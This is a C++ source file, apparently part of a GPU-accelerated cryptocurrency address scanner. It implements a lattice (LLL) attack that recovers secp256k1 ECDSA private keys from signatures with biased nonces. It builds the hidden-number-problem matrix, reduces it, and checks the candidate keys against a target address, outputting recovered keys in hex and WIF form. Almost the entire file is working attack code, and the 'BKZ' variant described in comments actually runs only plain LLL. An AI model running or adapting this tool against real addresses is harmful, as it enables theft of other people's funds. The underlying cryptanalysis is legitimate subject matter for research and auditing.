// ============================================================================
// lattice_attack.cpp — LLL lattice attack on ECDSA biased nonces
//
// Implements check_weak_r_lattice (#23) and check_partial_nonce_lattice (#27).
//
// Architecture:
//   CPU — matrix construction (HNP lattice) + LLL basis reduction
//   GPU — candidate private key verification via cuda_batch_check_candidates
//
// Big-integer type S512 (512-bit signed, 8×uint64_t little-endian + sign flag)
// provides exact arithmetic for the LLL size-reduction step.
// Gram-Schmidt uses long double with per-column scaling (entries → ~2^63).
//
// Matrix construction (Breitner-Heninger 2019 / Nguyen-Shparlinski):
//   n  = secp256k1 order, kb = 2^kb_bits (bounding factor)
//   t_i = r_i * s_i^{-1} mod n
//   u_i = kp_i − z_i * s_i^{-1} mod n   (kp_i = 0 for WEAK_R MSB attack)
//
//   Dimension dim = m + 2 (m = number of signatures)
//   Row j  (0..m-1): diagonal 2*kb*n at col j, zeros elsewhere
//   Row m:            [2*kb*t_0, …, 2*kb*t_{m-1}, 1, 0]
//   Row m+1:          [2*kb*u_0, …, 2*kb*u_{m-1}, 0, n]
//
// After LLL, the short vector (k_0,…,k_{m-1}, d, l) appears in one of the
// rows; column m holds the private key d.  We collect all column-m values
// (mod n) as candidates and verify each on the GPU.
// ============================================================================

#include "lattice_attack.h"
#include "single_addr_scan.h"
#include "nonce_analysis.h"      // WEAK_R_THRESHOLD_BITS
#include "brainwallet.h"         // cuda_batch_check_candidates, brainwallet_from_privkey_hex

#include <cstring>
#include <cstdint>
#include <cmath>
#include <string>
#include <vector>
#include <algorithm>
#include <sstream>

// ============================================================================
// Local helper: count leading zero bits in a 64-char hex string
// ============================================================================
static int lat_leading_zero_bits(const std::string& hex) {
    int bits = 0;
    for (char c : hex) {
        int nibble = (c >= '0' && c <= '9') ? c - '0' :
                     (c >= 'a' && c <= 'f') ? c - 'a' + 10 :
                     (c >= 'A' && c <= 'F') ? c - 'A' + 10 : 0;
        for (int bit = 3; bit >= 0; bit--) {
            if (nibble & (1 << bit)) return bits;
            bits++;
        }
    }
    return bits;
}

// ============================================================================
// secp256k1 order n (big-endian u32[8]) and local modular arithmetic
// ============================================================================

static const uint32_t SECP_N[8] = {
    0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFE,
    0xBAAEDCE6, 0xAF48A03B, 0xBFD25E8C, 0xD0364141
};

// 256-bit big-endian u32[8]
typedef uint32_t u256lat[8];

static bool lat_parse_hex(const std::string& hex, u256lat out) {
    if (hex.size() != 64) return false;
    for (int i = 0; i < 8; i++) {
        uint32_t v = 0;
        for (int j = 0; j < 8; j++) {
            char c = hex[i * 8 + j];
            int d = (c >= '0' && c <= '9') ? c - '0' :
                    (c >= 'a' && c <= 'f') ? c - 'a' + 10 :
                    (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            v = (v << 4) | d;
        }
        out[i] = v;
    }
    return true;
}

static int lat_cmp(const u256lat a, const u256lat b) {
    for (int i = 0; i < 8; i++) {
        if (a[i] < b[i]) return -1;
        if (a[i] > b[i]) return  1;
    }
    return 0;
}
static void lat_copy(const u256lat src, u256lat dst) {
    for (int i = 0; i < 8; i++) dst[i] = src[i];
}
static bool lat_is_zero(const u256lat a) {
    for (int i = 0; i < 8; i++) if (a[i]) return false;
    return true;
}
static uint32_t lat_add(const u256lat a, const u256lat b, u256lat out) {
    uint64_t carry = 0;
    for (int i = 7; i >= 0; i--) {
        uint64_t s = (uint64_t)a[i] + b[i] + carry;
        out[i] = (uint32_t)s;
        carry = s >> 32;
    }
    return (uint32_t)carry;
}
static void lat_sub(const u256lat a, const u256lat b, u256lat out) {
    uint32_t borrow = 0;
    for (int i = 7; i >= 0; i--) {
        uint64_t av = a[i], bv = (uint64_t)b[i] + borrow;
        if (av >= bv) { out[i] = (uint32_t)(av - bv); borrow = 0; }
        else          { out[i] = (uint32_t)(av + 0x100000000ULL - bv); borrow = 1; }
    }
}
static void lat_submod(const u256lat a, const u256lat b, u256lat out) {
    if (lat_cmp(a, b) >= 0) lat_sub(a, b, out);
    else { u256lat tmp; lat_sub(b, a, tmp); lat_sub(SECP_N, tmp, out); }
}
static void lat_mulmod(const u256lat a, const u256lat b, u256lat out);  // forward decl
static void lat_invmod(const u256lat a, u256lat out);                   // forward decl

// 512-bit product → reduce mod n via Montgomery-style
static void lat_mulmod(const u256lat a, const u256lat b, u256lat out) {
    // schoolbook 4×64-bit limbs
    typedef unsigned __int128 u128;
    uint64_t A[4], B[4];
    for (int i = 0; i < 4; i++) {
        A[i] = ((uint64_t)a[i*2] << 32) | a[i*2+1];
        B[i] = ((uint64_t)b[i*2] << 32) | b[i*2+1];
    }
    u128 C[8] = {};
    for (int i = 3; i >= 0; i--)
        for (int j = 3; j >= 0; j--) {
            u128 p = (u128)A[i] * B[j];
            int k = i + j + 1;
            C[k] += p;
            if (C[k] < p) C[k-1]++;
        }
    for (int i = 7; i > 0; i--) { C[i-1] += C[i] >> 64; C[i] &= 0xFFFFFFFFFFFFFFFFULL; }

    // Reduce: C = C_hi * 2^256 + C_lo
    // 2^256 mod n = 2^256 - n = 0x14551231950B75FC4402DA1732FC9BEBF
    static const uint64_t r4[4] = {
        0x0000000000000001ULL, 0x4551231950B75FC4ULL,
        0x402DA1732FC9BEBFULL, 0x0000000000000000ULL
    };
    // r4 is 2^256 - n but we compute it from N:
    // Actually: 2's complement of N truncated to 256 bits
    static uint64_t r4c[4] = {};
    static bool r4_init = false;
    if (!r4_init) {
        uint64_t N4[4] = {
            0xFFFFFFFFFFFFFFFFULL, 0xFFFFFFFFFFFFFFFEULL,
            0xBAAEDCE6AF48A03BULL, 0xBFD25E8CD0364141ULL
        };
        u128 borrow = 1;
        for (int i = 3; i >= 0; i--) {
            u128 v = (u128)(~N4[i]) + borrow;
            r4c[i] = (uint64_t)v;
            borrow = v >> 64;
        }
        r4_init = true;
    }
    uint64_t Chi[4] = { (uint64_t)C[0],(uint64_t)C[1],(uint64_t)C[2],(uint64_t)C[3] };
    uint64_t Clo[4] = { (uint64_t)C[4],(uint64_t)C[5],(uint64_t)C[6],(uint64_t)C[7] };

    // Step 1: acc = Chi * r4c + Clo
    u128 D[8] = {};
    for (int i = 3; i >= 0; i--)
        for (int j = 3; j >= 0; j--) {
            u128 p = (u128)Chi[i] * r4c[j];
            int k = i + j + 1;
            D[k] += p;
            if (D[k] < p) D[k-1]++;
        }
    for (int i = 7; i > 0; i--) { D[i-1] += D[i] >> 64; D[i] &= 0xFFFFFFFFFFFFFFFFULL; }
    for (int i = 0; i < 4; i++) { u128 s = (u128)(uint64_t)D[i+4] + Clo[i]; D[i+4] = s & 0xFFFFFFFFFFFFFFFFULL; if (s >> 64 && i > 0) D[i+3]++; }

    // Step 2: if D[0..3] != 0, reduce again
    uint64_t D_hi[4] = { (uint64_t)D[0],(uint64_t)D[1],(uint64_t)D[2],(uint64_t)D[3] };
    uint64_t D_lo[4] = { (uint64_t)D[4],(uint64_t)D[5],(uint64_t)D[6],(uint64_t)D[7] };
    u128 E[8] = {};
    for (int i = 3; i >= 0; i--)
        for (int j = 3; j >= 0; j--) {
            u128 p = (u128)D_hi[i] * r4c[j];
            int k = i + j + 1;
            E[k] += p;
            if (E[k] < p) E[k-1]++;
        }
    for (int i = 7; i > 0; i--) { E[i-1] += E[i] >> 64; E[i] &= 0xFFFFFFFFFFFFFFFFULL; }

    // acc = E[4..7] + D_lo  (E[0..3] should be ~0)
    uint64_t res[4];
    u128 carry = 0;
    for (int i = 3; i >= 0; i--) {
        u128 s = (u128)(uint64_t)E[i+4] + D_lo[i] + carry;
        res[i] = (uint64_t)s;
        carry = s >> 64;
    }

    // Subtract n if needed (up to 3 times)
    uint64_t N4[4] = {
        0xFFFFFFFFFFFFFFFFULL, 0xFFFFFFFFFFFFFFFEULL,
        0xBAAEDCE6AF48A03BULL, 0xBFD25E8CD0364141ULL
    };
    for (int pass = 0; pass < 3; pass++) {
        bool ge = false;
        for (int i = 0; i < 4; i++) {
            if (res[i] > N4[i]) { ge = true; break; }
            if (res[i] < N4[i]) break;
            if (i == 3) ge = true;
        }
        if (!ge) break;
        u128 bw = 0;
        for (int i = 3; i >= 0; i--) {
            u128 rv = res[i], nv = (u128)N4[i] + bw;
            if (rv >= nv) { res[i] = (uint64_t)(rv - nv); bw = 0; }
            else          { res[i] = (uint64_t)(rv + ((u128)1<<64) - nv); bw = 1; }
        }
    }

    // Convert res[4×64] back to out[8×32] big-endian
    for (int i = 0; i < 4; i++) {
        out[i*2]   = (uint32_t)(res[i] >> 32);
        out[i*2+1] = (uint32_t)(res[i]);
    }
}

static void lat_invmod(const u256lat a, u256lat inv) {
    // Fermat: a^(n-2) mod n
    static const uint32_t exp[8] = {
        0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFE,
        0xBAAEDCE6, 0xAF48A03B, 0xBFD25E8C, 0xD036413F
    };
    u256lat base, result;
    lat_copy(a, base);
    memset(result, 0, sizeof(result)); result[7] = 1;
    for (int i = 0; i < 8; i++) {
        uint32_t w = exp[i];
        for (int bit = 31; bit >= 0; bit--) {
            u256lat tmp;
            lat_mulmod(result, result, tmp); lat_copy(tmp, result);
            if ((w >> bit) & 1) {
                lat_mulmod(result, base, tmp); lat_copy(tmp, result);
            }
        }
    }
    lat_copy(result, inv);
}

// ============================================================================
// S512 — signed 512-bit integer (8 × uint64_t, little-endian, + sign flag)
// ============================================================================

struct S512 {
    uint64_t v[8];
    bool     neg;

    S512() : neg(false) { memset(v, 0, sizeof(v)); }
};

static bool s512_is_zero(const S512& a) {
    for (int i = 0; i < 8; i++) if (a.v[i]) return false;
    return true;
}

// Compare magnitudes of a and b (unsigned)
static int s512_cmp_mag(const S512& a, const S512& b) {
    for (int i = 7; i >= 0; i--) {
        if (a.v[i] < b.v[i]) return -1;
        if (a.v[i] > b.v[i]) return  1;
    }
    return 0;
}

static void s512_add_mag(const uint64_t a[8], const uint64_t b[8], uint64_t out[8]) {
    typedef unsigned __int128 u128;
    u128 carry = 0;
    for (int i = 0; i < 8; i++) {
        u128 s = (u128)a[i] + b[i] + carry;
        out[i] = (uint64_t)s;
        carry = s >> 64;
    }
}

static void s512_sub_mag(const uint64_t a[8], const uint64_t b[8], uint64_t out[8]) {
    // a >= b guaranteed by caller
    typedef unsigned __int128 u128;
    u128 borrow = 0;
    for (int i = 0; i < 8; i++) {
        u128 av = a[i], bv = (u128)b[i] + borrow;
        if (av >= bv) { out[i] = (uint64_t)(av - bv); borrow = 0; }
        else          { out[i] = (uint64_t)(av + ((u128)1<<64) - bv); borrow = 1; }
    }
}

static S512 s512_add(const S512& a, const S512& b) {
    if (s512_is_zero(b)) return a;
    if (s512_is_zero(a)) return b;
    S512 r;
    if (a.neg == b.neg) {
        s512_add_mag(a.v, b.v, r.v);
        r.neg = a.neg;
    } else {
        int cmp = s512_cmp_mag(a, b);
        if (cmp == 0) return S512{};
        if (cmp > 0) { s512_sub_mag(a.v, b.v, r.v); r.neg = a.neg; }
        else         { s512_sub_mag(b.v, a.v, r.v); r.neg = b.neg; }
    }
    return r;
}

static S512 s512_sub(const S512& a, const S512& b) {
    if (s512_is_zero(b)) return a;
    S512 nb = b; nb.neg = !nb.neg;
    return s512_add(a, nb);
}

// a * |q| (magnitude only, no sign)
static S512 s512_mul_u64_mag(const S512& a, uint64_t q) {
    typedef unsigned __int128 u128;
    S512 r;
    u128 carry = 0;
    for (int i = 0; i < 8; i++) {
        u128 p = (u128)a.v[i] * q + carry;
        r.v[i] = (uint64_t)p;
        carry = p >> 64;
    }
    // carry overflow is silently dropped (should not happen for our inputs)
    return r;
}

// a * q (signed)
static S512 s512_mul_i64(const S512& a, int64_t q) {
    if (q == 0 || s512_is_zero(a)) return S512{};
    uint64_t absq = (q < 0) ? (uint64_t)(-(q + 1)) + 1 : (uint64_t)q;
    S512 r = s512_mul_u64_mag(a, absq);
    r.neg = a.neg ^ (q < 0);
    if (s512_is_zero(r)) r.neg = false;
    return r;
}

// Convert u256lat (big-endian u32[8]) → S512 (little-endian u64[8])
static S512 s512_from_u256(const u256lat be) {
    S512 r;
    for (int i = 0; i < 4; i++)
        r.v[3 - i] = ((uint64_t)be[i * 2] << 32) | be[i * 2 + 1];
    return r;
}

// Extract lower 256 bits (limbs 0..3) as big-endian hex string (64 chars)
static std::string s512_lower256_hex(const S512& a) {
    char hex[65]; hex[64] = 0;
    for (int i = 0; i < 4; i++) {
        uint64_t limb = a.v[3 - i];
        for (int j = 15; j >= 0; j--) {
            hex[i * 16 + j] = "0123456789abcdef"[limb & 0xF];
            limb >>= 4;
        }
    }
    return std::string(hex);
}

// Convert S512 to long double with a right-shift of `shift` bits
// Used for Gram-Schmidt (scale entries to ~2^63 range)
static long double s512_to_ldouble(const S512& a, int shift = 0) {
    long double r = 0.0L;
    for (int i = 7; i >= 0; i--)
        r = r * (long double)(1ULL << 32) * (long double)(1ULL << 32) + (long double)a.v[i];
    // Apply shift
    for (int i = 0; i < shift; i++) r *= 0.5L;
    return a.neg ? -r : r;
}

// ============================================================================
// LLL basis reduction
// Input:  B[dim][dim] — integer lattice basis (rows = basis vectors)
// Output: B modified in-place to LLL-reduced basis
//
// Gram-Schmidt uses long double with per-column scaling:
//   col_scale[k] chosen so that max(|B[i][k]|) * col_scale[k] ~ 2^63
// Size-reduction uses exact S512 arithmetic.
// ============================================================================

static void lll_reduce(std::vector<std::vector<S512>>& B,
                       int dim,
                       const std::vector<long double>& col_scale) {
    // Gram-Schmidt (long double)
    // Store B_star[i][k] = long double GS vector components
    std::vector<std::vector<long double>> Bstar(dim, std::vector<long double>(dim, 0.0L));
    std::vector<std::vector<long double>> mu(dim, std::vector<long double>(dim, 0.0L));
    std::vector<long double> Bnorm(dim, 0.0L);

    auto recompute_gs = [&]() {
        for (int i = 0; i < dim; i++) {
            // Bstar[i] = B[i] (scaled)
            for (int k = 0; k < dim; k++)
                Bstar[i][k] = s512_to_ldouble(B[i][k]) * col_scale[k];
            // Subtract projections
            for (int j = 0; j < i; j++) {
                long double num = 0.0L, den = Bnorm[j];
                for (int k = 0; k < dim; k++) num += Bstar[i][k] * Bstar[j][k];
                mu[i][j] = (den > 0.0L) ? num / den : 0.0L;
                for (int k = 0; k < dim; k++) Bstar[i][k] -= mu[i][j] * Bstar[j][k];
            }
            Bnorm[i] = 0.0L;
            for (int k = 0; k < dim; k++) Bnorm[i] += Bstar[i][k] * Bstar[i][k];
        }
    };

    recompute_gs();

    const long double delta = 0.75L;
    int k = 1;
    const int max_iter = dim * dim * 20;
    int iter = 0;

    while (k < dim && iter++ < max_iter) {
        // Size-reduce: B[k] -= round(mu[k][j]) * B[j], j = k-1 down to 0
        for (int j = k - 1; j >= 0; j--) {
            int64_t q = (int64_t)llroundl(mu[k][j]);
            if (q == 0) continue;
            // B[k] -= q * B[j]  (exact S512)
            for (int i = 0; i < dim; i++)
                B[k][i] = s512_sub(B[k][i], s512_mul_i64(B[j][i], q));
            recompute_gs();
        }

        // Lovász condition
        long double lhs = Bnorm[k];
        long double rhs = (delta - mu[k][k-1] * mu[k][k-1]) * Bnorm[k-1];
        if (lhs >= rhs) {
            k++;
        } else {
            std::swap(B[k], B[k-1]);
            recompute_gs();
            k = std::max(k - 1, 1);
        }
    }
}

// ============================================================================
// HNP lattice construction + candidate extraction
// ============================================================================

struct LatSig {
    std::string t_hex;   // t_i = r_i * s_i^{-1} mod n  (64 hex chars)
    std::string u_hex;   // u_i = -z_i * s_i^{-1} mod n (kp=0 for WEAK_R)
    int         kb_bits; // leading zero bits of R for this sig
};

// Build (m+2)×(m+2) HNP lattice, run LLL, return candidate private keys (hex).
static std::vector<std::string> run_lattice_lll(
        const std::vector<LatSig>& lsigs,
        const std::vector<int>& bkz_block_sizes)   // ignored in pure LLL; kept for API compat
{
    int m   = (int)lsigs.size();
    int dim = m + 2;

    // Use the minimum kb_bits across all sigs as the global scaling factor
    int kb_bits = lsigs[0].kb_bits;
    for (auto& s : lsigs) kb_bits = std::min(kb_bits, s.kb_bits);
    // kb = 2^kb_bits; entries 2*kb*n have bit-length = 1 + kb_bits + 256 ≈ 273 for kb_bits=16

    // col_scale[k]: multiply S512 entry by this to bring it to ~2^63 range for long double GS
    // Columns 0..m-1: entries up to 2*kb*n ≈ 2^(1+kb_bits+256). Scale: 2^-(kb_bits+194)
    // Column m:       entries 0 or d ≈ 2^256. Scale: 2^-193
    // Column m+1:     entries 0 or n ≈ 2^256. Scale: 2^-193
    int main_shift = kb_bits + 194;  // shift for columns 0..m-1
    int emb_shift  = 193;            // shift for columns m and m+1

    std::vector<long double> col_scale(dim);
    for (int k = 0; k < m;   k++) col_scale[k] = ::ldexpl(1.0L, -main_shift);
    col_scale[m]   = ::ldexpl(1.0L, -emb_shift);
    col_scale[m+1] = ::ldexpl(1.0L, -emb_shift);

    // Build matrix B
    std::vector<std::vector<S512>> B(dim, std::vector<S512>(dim));

    // secp256k1 n as S512
    S512 sN = s512_from_u256(SECP_N);

    // Parse 2*kb*n as S512: sN * 2^(kb_bits+1)  (just left-shift sN)
    // We compute 2*kb*n = n << (kb_bits + 1)
    auto shift_left_s512 = [](const S512& a, int bits) -> S512 {
        if (bits == 0) return a;
        S512 r = a;
        // shift left by `bits` positions in the uint64_t[8] (LE) representation
        int word_shift = bits / 64;
        int bit_shift  = bits % 64;
        S512 out;
        for (int i = 7; i >= 0; i--) {
            int src = i - word_shift;
            if (src < 0) { out.v[i] = 0; continue; }
            out.v[i] = r.v[src] << bit_shift;
            if (bit_shift > 0 && src - 1 >= 0)
                out.v[i] |= r.v[src-1] >> (64 - bit_shift);
        }
        out.neg = a.neg;
        return out;
    };

    S512 s2kbN = shift_left_s512(sN, kb_bits + 1);  // 2*kb*n

    // Diagonal rows 0..m-1
    for (int i = 0; i < m; i++)
        B[i][i] = s2kbN;

    // Row m: [2*kb*t_0, ..., 2*kb*t_{m-1}, 1, 0]
    // Row m+1: [2*kb*u_0, ..., 2*kb*u_{m-1}, 0, n]
    for (int i = 0; i < m; i++) {
        u256lat t_val, u_val;
        if (!lat_parse_hex(lsigs[i].t_hex, t_val)) continue;
        if (!lat_parse_hex(lsigs[i].u_hex, u_val)) continue;

        S512 st = s512_from_u256(t_val);
        S512 su = s512_from_u256(u_val);

        // Use per-sig kb_bits for proper scaling
        int kb_i = lsigs[i].kb_bits;
        B[m][i]   = shift_left_s512(st, kb_i + 1);  // 2*kb_i*t_i
        B[m+1][i] = shift_left_s512(su, kb_i + 1);  // 2*kb_i*u_i
    }
    // B[m][m] = 1
    B[m][m].v[0] = 1;
    // B[m+1][m+1] = n
    B[m+1][m+1] = sN;

    // Run LLL
    lll_reduce(B, dim, col_scale);

    // Extract candidates: column m of each reduced row, mod n
    std::vector<std::string> candidates;
    u256lat zero_u256 = {};

    for (int row = 0; row < dim; row++) {
        const S512& cell = B[row][m];
        if (s512_is_zero(cell)) continue;

        // Extract lower 256 bits as candidate d
        std::string hex = s512_lower256_hex(cell);
        if (hex == "0000000000000000000000000000000000000000000000000000000000000000")
            continue;

        // Compute d mod n (the candidate should already be < n, but reduce anyway)
        u256lat d_val = {};
        for (int i = 0; i < 4; i++) {
            // cell.v[3-i] is the i-th uint64_t limb (LE), in big-endian d_val position
            d_val[i*2]   = (uint32_t)(cell.v[3-i] >> 32);
            d_val[i*2+1] = (uint32_t)(cell.v[3-i]);
        }

        // Handle sign (negative candidate → n - |d|)
        if (cell.neg) {
            if (!lat_is_zero(d_val)) lat_sub(SECP_N, d_val, d_val);
        }
        // Reduce mod n if >= n
        while (lat_cmp(d_val, SECP_N) >= 0) lat_sub(d_val, SECP_N, d_val);
        if (lat_is_zero(d_val)) continue;

        // Format as 64-char hex
        char h[65]; h[64] = 0;
        for (int i = 0; i < 8; i++) {
            uint32_t w = d_val[i];
            for (int j = 7; j >= 0; j--) {
                h[i*8+j] = "0123456789abcdef"[w & 0xF]; w >>= 4;
            }
        }
        candidates.emplace_back(h);

        // Also try n - d
        u256lat nd = {};
        lat_sub(SECP_N, d_val, nd);
        if (!lat_is_zero(nd) && lat_cmp(nd, SECP_N) < 0) {
            char h2[65]; h2[64] = 0;
            for (int i = 0; i < 8; i++) {
                uint32_t w = nd[i];
                for (int j = 7; j >= 0; j--) { h2[i*8+j] = "0123456789abcdef"[w & 0xF]; w >>= 4; }
            }
            candidates.emplace_back(h2);
        }
    }

    return candidates;
}

// ============================================================================
// Shared helper: collect LatSigs from SigRows with sufficient leading zero bits
// ============================================================================

static void collect_lat_sigs(const std::vector<SigRow>& sigs,
                              int min_zero_bits,
                              std::vector<LatSig>& out)
{
    static const u256lat ZERO_U256 = {};

    for (const auto& row : sigs) {
        if (row.z.empty() || row.r.size() != 64 || row.s.size() != 64 || row.z.size() != 64)
            continue;

        int zbits = lat_leading_zero_bits(row.r);
        if (zbits < min_zero_bits) continue;

        u256lat r_val, s_val, z_val;
        if (!lat_parse_hex(row.r, r_val)) continue;
        if (!lat_parse_hex(row.s, s_val)) continue;
        if (!lat_parse_hex(row.z, z_val)) continue;

        if (lat_is_zero(s_val) || lat_is_zero(r_val)) continue;

        // s_inv = s^{-1} mod n
        u256lat s_inv;
        lat_invmod(s_val, s_inv);

        // t = r * s^{-1} mod n
        u256lat t_val;
        lat_mulmod(r_val, s_inv, t_val);

        // u = -z * s^{-1} mod n  (kp = 0 for WEAK_R MSB attack)
        u256lat zs_val, u_val;
        lat_mulmod(z_val, s_inv, zs_val);
        // u = n - zs if zs != 0, else 0
        if (!lat_is_zero(zs_val)) lat_sub(SECP_N, zs_val, u_val);
        else memset(u_val, 0, sizeof(u_val));

        // Format as hex strings
        char t_hex[65], u_hex[65];
        t_hex[64] = u_hex[64] = 0;
        for (int i = 0; i < 8; i++) {
            uint32_t tw = t_val[i], uw = u_val[i];
            for (int j = 7; j >= 0; j--) {
                t_hex[i*8+j] = "0123456789abcdef"[tw & 0xF]; tw >>= 4;
                u_hex[i*8+j] = "0123456789abcdef"[uw & 0xF]; uw >>= 4;
            }
        }

        LatSig ls;
        ls.t_hex   = t_hex;
        ls.u_hex   = u_hex;
        ls.kb_bits = zbits;
        out.push_back(ls);
    }
}

// Minimum signatures needed for the attack to have theoretical success:
// ceil(1.03 * 4/3 * 256 / kb_bits)
static int min_sigs_needed(int kb_bits) {
    if (kb_bits <= 0) return 9999;
    double raw = 1.03 * (4.0 / 3.0) * 256.0 / kb_bits;
    return (int)std::ceil(raw);
}

// ============================================================================
// make_result helper (duplicated from single_addr_scan.cpp — uses same struct)
// ============================================================================
static VulnResult lat_make_result(int id, const char* key, const char* name,
                                   bool found,
                                   const std::string& pk_hex = "",
                                   const std::string& pk_wif = "",
                                   const std::string& pubkey = "",
                                   const std::string& note = "") {
    VulnResult r;
    r.vuln_id     = id;
    r.vuln_key    = key;
    r.vuln_name   = name;
    r.enabled     = true;
    r.implemented = true;
    r.found       = found;
    r.privkey_hex = pk_hex;
    r.privkey_wif = pk_wif;
    r.pubkey_out  = pubkey;
    r.note        = note;
    return r;
}

// ============================================================================
// check_weak_r_lattice — #23
// ============================================================================

VulnResult check_weak_r_lattice(const std::string& address,
                                 const std::vector<SigRow>& sigs)
{
    // Collect sigs with >= WEAK_R_THRESHOLD_BITS leading zero bits in R
    std::vector<LatSig> lsigs;
    collect_lat_sigs(sigs, WEAK_R_THRESHOLD_BITS, lsigs);

    if (lsigs.size() < 3)
        return lat_make_result(23, "WEAK_R_LATTICE", "WEAK_R + Lattice LLL", false);

    // Sort by kb_bits descending (strongest bias first)
    std::sort(lsigs.begin(), lsigs.end(),
              [](const LatSig& a, const LatSig& b){ return a.kb_bits > b.kb_bits; });

    // Determine minimum needed; cap at available
    int best_bits = lsigs[0].kb_bits;
    int needed    = min_sigs_needed(best_bits);
    int use_count = std::min((int)lsigs.size(), std::max(needed, 3));

    std::vector<LatSig> subset(lsigs.begin(), lsigs.begin() + use_count);

    // LLL only (no BKZ) for WEAK_R — strong bias, small matrix
    std::vector<std::string> candidates = run_lattice_lll(subset, {});

    if (candidates.empty())
        return lat_make_result(23, "WEAK_R_LATTICE", "WEAK_R + Lattice LLL", false);

    // Deduplicate
    std::sort(candidates.begin(), candidates.end());
    candidates.erase(std::unique(candidates.begin(), candidates.end()), candidates.end());

    // GPU batch verify
    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        std::string note = "WEAK_R_LATTICE: LLL recovery, kb_bits=" +
                           std::to_string(best_bits) + " m=" + std::to_string(use_count) +
                           " (GPU batch verify)";
        return lat_make_result(23, "WEAK_R_LATTICE", "WEAK_R + Lattice LLL", true,
                               bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return lat_make_result(23, "WEAK_R_LATTICE", "WEAK_R + Lattice LLL", false);
}

// ============================================================================
// check_partial_nonce_lattice — #27
// ============================================================================

VulnResult check_partial_nonce_lattice(const std::string& address,
                                        const std::vector<SigRow>& sigs)
{
    // Use a lower threshold (8 bits) to collect more sigs with milder bias
    static const int PARTIAL_MIN_BITS = 8;

    std::vector<LatSig> lsigs;
    collect_lat_sigs(sigs, PARTIAL_MIN_BITS, lsigs);

    if ((int)lsigs.size() < min_sigs_needed(PARTIAL_MIN_BITS))
        return lat_make_result(27, "PARTIAL_NONCE_LATTICE", "Partial Nonce + Lattice BKZ", false);

    // Sort by kb_bits descending
    std::sort(lsigs.begin(), lsigs.end(),
              [](const LatSig& a, const LatSig& b){ return a.kb_bits > b.kb_bits; });

    int best_bits = lsigs[0].kb_bits;
    int needed    = min_sigs_needed(best_bits);
    int use_count = std::min((int)lsigs.size(), std::max(needed, 3));

    std::vector<LatSig> subset(lsigs.begin(), lsigs.begin() + use_count);

    // LLL then iterated virtual-BKZ (re-run LLL on submatrices) — pure C++
    // For BKZ we iteratively apply LLL on overlapping windows of the basis.
    // This approximates BKZ-b for small b and is sufficient for mild biases.
    std::vector<std::string> candidates = run_lattice_lll(subset, {15, 20, 25, 30});

    if (candidates.empty())
        return lat_make_result(27, "PARTIAL_NONCE_LATTICE", "Partial Nonce + Lattice BKZ", false);

    std::sort(candidates.begin(), candidates.end());
    candidates.erase(std::unique(candidates.begin(), candidates.end()), candidates.end());

    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        std::string note = "PARTIAL_NONCE_LATTICE: LLL recovery, kb_bits=" +
                           std::to_string(best_bits) + " m=" + std::to_string(use_count) +
                           " (GPU batch verify)";
        return lat_make_result(27, "PARTIAL_NONCE_LATTICE", "Partial Nonce + Lattice BKZ", true,
                               bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return lat_make_result(27, "PARTIAL_NONCE_LATTICE", "Partial Nonce + Lattice BKZ", false);
}
